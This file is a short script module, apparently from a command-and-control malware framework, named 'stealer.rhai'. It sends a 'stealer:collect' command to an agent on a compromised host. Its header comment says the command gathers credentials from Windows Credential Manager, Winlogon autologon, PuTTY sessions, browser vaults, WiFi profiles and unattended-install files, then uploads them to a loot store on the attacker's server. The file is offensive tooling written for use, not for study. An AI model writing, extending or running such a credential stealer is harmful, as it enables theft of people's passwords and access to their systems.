// modules/stealer.rhai
// Full credential stealer. Drives the agent's built-in `stealer:collect`
// command, which gathers credentials from every reachable source
// (Credential Manager, Winlogon autologon, PuTTY sessions, browser vault
// files, WiFi profiles, unattended-install files), uploads the raw
// artifacts to the loot store, and emits the structured STEALER_DUMP log
// the server ingests into loot/<pcname>/output/stealer/logs.
fn run(session_id) {
    print("Module 'Stealer' started for Session: " + session_id);
    send_c2_command(session_id, "stealer:collect");
    return "Stealer collection queued for Session " + session_id;
}
